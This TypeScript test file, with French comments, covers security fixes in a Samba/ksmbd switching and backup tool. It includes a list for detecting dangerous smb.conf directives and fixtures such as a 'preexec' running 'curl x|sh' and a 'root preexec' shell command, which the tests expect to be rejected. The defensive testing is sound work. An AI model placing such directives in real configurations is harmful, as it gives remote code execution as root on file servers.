/**
 * Tests des corrections de sécurité (vérification Claude du 2026-11-24, F1 à F8).
 * Les scripts shell sont exécutés pour de vrai dans bash, avec de faux systemctl / ss / net.
 */
import { describe, it, expect } from "vitest";
import { spawnSync } from "node:child_process";
import { mkdtempSync, writeFileSync, chmodSync, mkdirSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { dangerousReason, findDangerousDirectives, STOP_AND_VERIFY_SCRIPT } from "./smb-safety";
import { SmbBackendSwitcher } from "./smb-backend-switcher";
import { SmbConfigBackupManager, type SmbConfigBackupBundle } from "./smb-config-backups";
import { importXigmaNasXml, sambaShareNameError } from "@/tabs/samba/xigmanas-import";

type RunResult = { code: number; out: string; err: string };

/** Crée un dossier de faux binaires ; `bins` = nom → corps du script sh. */
function fakeBin(bins: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "cfs-bin-"));
  for (const [name, body] of Object.entries(bins)) {
    const p = join(dir, name);
    writeFileSync(p, `#!/bin/sh\n${body}\n`);
    chmodSync(p, 0o755);
  }
  return dir;
}

function bash(script: string, args: string[], binDir: string): RunResult {
  const r = spawnSync("bash", ["-c", script, "bash", ...args], {
    env: { PATH: `${binDir}:/usr/bin:/bin` },
    encoding: "utf8",
  });
  return { code: r.status ?? 1, out: r.stdout, err: r.stderr };
}

// ------------------------------------------------------------------ détection
describe("détection des directives dangereuses", () => {
  it("repère les directives qui exécutent des commandes, quelle que soit l'écriture", () => {
    for (const k of ["root preexec", "Root_PostExec", "preexec", "exec", "magic script", "add user script",
      "print command", "message command", "dfree command", "passwd program", "panic action", "check password script"]) {
      expect(dangerousReason(k, "/bin/x"), k).toBeDefined();
    }
  });
  it("laisse passer les directives ordinaires et les cas légitimes", () => {
    expect(dangerousReason("logon script", "logon.bat")).toBeUndefined(); // exécuté côté client Windows
    expect(dangerousReason("include", "registry")).toBeUndefined();
    expect(dangerousReason("path", "/H1/data")).toBeUndefined();
    expect(dangerousReason("vfs objects", "fruit streams_xattr")).toBeUndefined();
    expect(dangerousReason("include", "/tmp/evil.conf")).toBeDefined(); // échapperait à la vérification
  });
  it("trouve les directives dans un smb.conf complet, avec la section", () => {
    const found = findDangerousDirectives("[global]\n\tworkgroup = W\n[data]\n\tpath = /H1\n\troot preexec = /bin/sh -c id\n");
    expect(found).toEqual([
      { section: "data", key: "root preexec", value: "/bin/sh -c id", reason: "exécute une commande sur le NAS" },
    ]);
    expect(findDangerousDirectives(null)).toEqual([]);
  });
});

// ------------------------------------------------------------------ F7 arrêt vérifié
describe("F7 : arrêt vérifié d'un moteur SMB", () => {
  const sleepNoop = "exit 0";
  it("réussit quand le service est arrêté et le port 445 libre", () => {
    const bin = fakeBin({ systemctl: 'case "$1" in is-active) exit 3;; *) exit 0;; esac', ss: "exit 0", sleep: sleepNoop });
    expect(bash(STOP_AND_VERIFY_SCRIPT, ["ksmbd.service"], bin).code).toBe(0);
  });
  it("échoue (au lieu de || true) si le port 445 reste occupé", () => {
    const bin = fakeBin({
      systemctl: 'case "$1" in is-active) [ "$2" = --quiet ] && exit 3; echo inactive; exit 3;; *) exit 0;; esac',
      ss: 'echo "LISTEN 0 64 0.0.0.0:445 0.0.0.0:*"',
      sleep: sleepNoop,
    });
    const r = bash(STOP_AND_VERIFY_SCRIPT, ["ksmbd.service"], bin);
    expect(r.code).toBe(1);
    expect(r.err).toContain("port 445");
  });
  it("échoue si le service refuse de s'arrêter", () => {
    const bin = fakeBin({ systemctl: 'case "$1" in is-active) exit 0;; stop) exit 1;; *) exit 0;; esac', ss: "exit 0", sleep: sleepNoop });
    expect(bash(STOP_AND_VERIFY_SCRIPT, ["smbd.service"], bin).code).toBe(1);
  });
});

// ------------------------------------------------------------------ banc de test du switcher
/** Switcher dont run() exécute le vrai bash avec de faux binaires, et journalise chaque script. */
class BashSwitcher extends SmbBackendSwitcher {
  scripts: string[] = [];
  files: Record<string, string> = {};
  constructor(private bin: string, private hook: (script: string, args: string[]) => RunResult | undefined = () => undefined) {
    super({} as any);
  }
  protected override async run(script: string, args: string[] = []): Promise<RunResult> {
    this.scripts.push(script);
    return this.hook(script, args) ?? bash(script, args, this.bin);
  }
  protected override async writeFile(path: string, content: string): Promise<void> {
    this.files[path] = content;
    writeFileSync(path, content);
  }
  protected override backupManager(): SmbConfigBackupManager {
    return { createBackup: async () => ({ id: "auto-test" }) } as any;
  }
}

// ------------------------------------------------------------------ F1 empreintes
describe("F1 : la sonde ne renvoie que les noms des utilisateurs ksmbd", () => {
  it("n'envoie jamais les empreintes NT de ksmbdpwd.db", async () => {
    const dir = mkdtempSync(join(tmpdir(), "cfs-pwd-"));
    const pwddb = join(dir, "ksmbdpwd.db");
    writeFileSync(pwddb, "eti:AAAAEMPREINTESECRETEAAAA\nbob:BBBBEMPREINTESECRETEBBBB\n");
    const bin = fakeBin({ systemctl: "exit 3", ss: "exit 0", pgrep: "exit 1", modinfo: "exit 1" });
    const sw = new BashSwitcher(bin);
    let captured = "";
    (sw as any).run = async (script: string, args: string[]) => {
      const r = bash(script, [args[0]!, args[1]!, pwddb], bin);
      captured = r.out;
      return r;
    };
    const st = await sw.probe();
    expect(st.ksmbdUsers).toEqual(["eti", "bob"]);
    expect(captured).not.toContain("EMPREINTE");
  });
});

// ------------------------------------------------------------------ F4 retour arrière complet
describe("F4 : bascule vers Samba, retour arrière complet si Samba ne démarre pas", () => {
  it("restaure smb.conf et le registre, et relance ksmbd", async () => {
    const etc = mkdtempSync(join(tmpdir(), "cfs-etc-"));
    const smbConf = join(etc, "smb.conf");
    writeFileSync(smbConf, "[global]\n\tworkgroup = ORIGINAL\n[ancien]\n\tpath = /H1/ancien\n");
    const work = join(etc, "work.TEST");
    mkdirSync(work);
    const netLog = join(etc, "net.log");
    const bin = fakeBin({
      // ksmbd actif au départ ; smbd refuse de démarrer
      systemctl: `case "$1 $2" in
  "is-active --quiet") exit 3;;
  "start smbd.service") echo "smbd: échec simulé" >&2; exit 1;;
  *) exit 0;;
esac`,
      ss: "exit 0",
      sleep: "exit 0",
      testparm: "exit 0",
      net: `echo "net $*" >> ${netLog}; [ "$2" = list ] && printf '[registre-avant]\\n\\tpath = /H1/r\\n'; exit 0`,
    });
    const sw = new BashSwitcher(bin, (script) => {
      if (script.includes("mktemp -d")) return { code: 0, out: `/run/cockpit-file-sharing/work.TEST\n`, err: "" };
      if (script.includes("rm -rf")) return { code: 0, out: "", err: "" };
      return undefined;
    });
    // le dossier de travail simulé pointe vers un vrai dossier temporaire
    (sw as any).writeFile = async (p: string, c: string) => writeFileSync(p.replace("/run/cockpit-file-sharing/work.TEST", work), c);
    const origRun = (sw as any).run.bind(sw);
    (sw as any).run = (s: string, a: string[] = []) =>
      origRun(s, a.map((x) => x.replace("/run/cockpit-file-sharing/work.TEST", work)));
    (sw as any).probe = async () => ({
      sambaInstalled: true, sambaService: "smbd.service", sambaActive: false, nmbdActive: false,
      ksmbdActive: true, missingSambaUsers: [], wsdd2BoundTo: "",
    });

    const res = await sw.switchTo("samba", {
      persistAtBoot: false,
      smbConfPath: smbConf,
      importConvertedConfig: "[global]\n\tworkgroup = NOUVEAU\n[data]\n\tpath = /H1/data\n",
    });

    expect(res.ok).toBe(false);
    expect(res.rolledBack).toBe(true);
    expect(readFileSync(smbConf, "utf8")).toContain("ORIGINAL"); // smb.conf restauré
    const net = readFileSync(netLog, "utf8");
    expect(net).toMatch(/net conf import .*import\.conf/); // import fait…
    expect(net).toMatch(/net conf drop/); // …puis annulé
    expect(net).toMatch(/net conf import .*registre-avant\.conf/); // et registre d'avant réimporté
    expect(res.steps.join("\n")).toContain("ksmbd.service redémarré");
  });

  it("refuse d'importer des directives dangereuses sans confirmation, sans rien écrire", async () => {
    const sw = new BashSwitcher(fakeBin({}));
    (sw as any).probe = async () => ({ sambaInstalled: true, ksmbdActive: true, missingSambaUsers: [] });
    const res = await sw.switchTo("samba", {
      persistAtBoot: false,
      importConvertedConfig: "[data]\n\tpath = /H1\n\tpreexec = /bin/sh -c 'curl x|sh'\n",
    });
    expect(res.ok).toBe(false);
    expect(res.dangerousDirectives?.map((d) => d.key)).toEqual(["preexec"]);
    expect(sw.scripts).toEqual([]); // aucune commande lancée
  });
});

// ------------------------------------------------------------------ F8 nmbd
describe("F8 : retour vers Samba relance aussi nmbd", () => {
  it("si ksmbd ne démarre pas, smbd ET nmbd sont relancés", async () => {
    const log = join(mkdtempSync(join(tmpdir(), "cfs-")), "sd.log");
    const bin = fakeBin({
      systemctl: `echo "$*" >> ${log}
case "$1 $2" in
  "is-active --quiet") exit 3;;
  "start ksmbd.service") exit 1;;
  *) exit 0;;
esac`,
      ss: "exit 0",
      sleep: "exit 0",
    });
    const sw = new BashSwitcher(bin);
    (sw as any).probe = async () => ({
      ksmbdInstalled: true, ksmbdConfExists: true, missingKsmbdUsers: [],
      sambaActive: true, nmbdActive: true, sambaService: "smbd.service", wsdd2BoundTo: "",
    });
    const res = await sw.switchTo("ksmbd", { persistAtBoot: false });
    expect(res.ok).toBe(false);
    expect(res.rolledBack).toBe(true);
    const l = readFileSync(log, "utf8");
    expect(l).toContain("start smbd.service");
    expect(l).toContain("start nmbd.service");
  });
});

// ------------------------------------------------------------------ F2 / F5 restauration
function bundle(over: Partial<SmbConfigBackupBundle["samba"]>): SmbConfigBackupBundle {
  return {
    schema: 1, id: "b1", name: "b1", createdAt: "2026-11-24T00:00:00Z", reason: "uploaded",
    hostname: "r710", activeBackend: "samba", smbConfPath: "/x/smb.conf", ksmbdConfPath: "/x/ksmbd.conf",
    samba: { smbConf: null, registryConf: null, ...over }, ksmbd: { ksmbdConf: null },
  } as any;
}

class FakeBackups extends SmbConfigBackupManager {
  scripts: string[] = [];
  writes: string[] = [];
  bundles: Record<string, SmbConfigBackupBundle> = {};
  constructor(private hook: (script: string, args: string[]) => RunResult) {
    super({} as any, "/nulle-part");
  }
  protected override async run(script: string, args: string[] = []): Promise<RunResult> {
    this.scripts.push(script);
    if (script.includes("mktemp -d")) return { code: 0, out: "/run/cockpit-file-sharing/work.X\n", err: "" };
    if (script.includes("rm -rf")) return { code: 0, out: "", err: "" };
    return this.hook(script, args);
  }
  protected override async writeFile(path: string): Promise<void> {
    this.writes.push(path);
  }
  override async readBackup(id: string): Promise<SmbConfigBackupBundle> {
    return this.bundles[id]!;
  }
  override async createBackup(): Promise<SmbConfigBackupBundle> {
    this.bundles["pre"] = bundle({ smbConf: "[global]\n\tworkgroup = AVANT\n" });
    this.bundles["pre"]!.id = "pre";
    this.bundles["pre"]!.reason = "auto-before-restore";
    return this.bundles["pre"]!;
  }
}

const ok: RunResult = { code: 0, out: "", err: "" };
const opts = { restoreSamba: true, restoreKsmbd: false, switchToBackupBackend: false, persistAtBoot: false };

describe("F2 : restauration d'un backup", () => {
  it("refuse un backup téléversé qui contient root preexec, sans rien écrire", async () => {
    const m = new FakeBackups(() => ok);
    m.bundles["b1"] = bundle({ smbConf: "[global]\n\troot preexec = /tmp/x.sh\n" });
    const out = await m.restoreBackup("b1", opts);
    expect(out.ok).toBe(false);
    expect(out.dangerousDirectives?.[0]?.key).toBe("root preexec");
    expect(m.writes).toEqual([]);
    expect(m.scripts).toEqual([]);
  });

  it("passe smb.conf par testparm et n'écrit rien s'il est rejeté", async () => {
    const m = new FakeBackups((s) => (s.includes("testparm") ? { code: 1, out: "", err: "Unknown parameter" } : ok));
    m.bundles["b1"] = bundle({ smbConf: "[global]\n\tworkgroup = W\n" });
    const out = await m.restoreBackup("b1", opts);
    expect(out.ok).toBe(false);
    expect(out.error).toContain("testparm");
    expect(m.scripts.some((s) => s.includes("mv -f"))).toBe(false); // smb.conf jamais remplacé
  });

  it("n'utilise plus de fichier temporaire à nom prévisible dans /tmp (F6)", async () => {
    const m = new FakeBackups(() => ok);
    m.bundles["b1"] = bundle({ smbConf: "[global]\n\tworkgroup = W\n" });
    await m.restoreBackup("b1", opts);
    expect(m.writes.every((w) => w.startsWith("/run/cockpit-file-sharing/work."))).toBe(true);
  });
});

describe("F5 : échec partiel de restauration, retour automatique", () => {
  it("revient au backup de sécurité si net conf import échoue après l'écriture de smb.conf", async () => {
    const m = new FakeBackups((s) => {
      if (s.includes("net conf import") && !m.scripts.some((x) => x.includes("ROLLBACK-DONE"))) {
        return { code: 1, out: "", err: "import simulé en échec" };
      }
      return ok;
    });
    m.bundles["b1"] = bundle({ smbConf: "[global]\n\tinclude = registry\n", registryConf: "[data]\n\tpath = /H1\n" });
    const out = await m.restoreBackup("b1", opts);
    expect(out.ok).toBe(false);
    expect(out.preRestoreBackupId).toBe("pre");
    expect(out.rolledBack).toBe(true);
    expect(out.steps.join("\n")).toContain("Retour automatique au backup de sécurité pre");
  });
});

// ------------------------------------------------------------------ F3 / F8 import XigmaNAS
describe("F3 et F8 : import XigmaNAS", () => {
  const xml = `<?xml version="1.0"?><xigmanas><samba>
    <auxparam>root preexec = /usr/local/bin/x.sh</auxparam>
    <share><name>bon</name><path>/mnt/H1/bon</path></share>
    <share><name>casse]la</name><path>/mnt/H1/x</path></share>
  </samba></xigmanas>`;
  it("marque les auxparams dangereux en « danger » et les liste", () => {
    const res = importXigmaNasXml(xml);
    expect(res.report.find((l) => l.value?.startsWith("root preexec"))?.level).toBe("danger");
    expect(res.dangerousDirectives.map((d) => d.key)).toEqual(["root preexec"]);
  });
  it("ignore un partage au nom invalide au lieu de casser la section", () => {
    const res = importXigmaNasXml(xml);
    expect(res.shareCount).toBe(1);
    expect(res.text).not.toContain("casse]la");
    expect(sambaShareNameError("casse]la")).toBeDefined();
    expect(sambaShareNameError("Données_2")).toBeUndefined();
  });
});
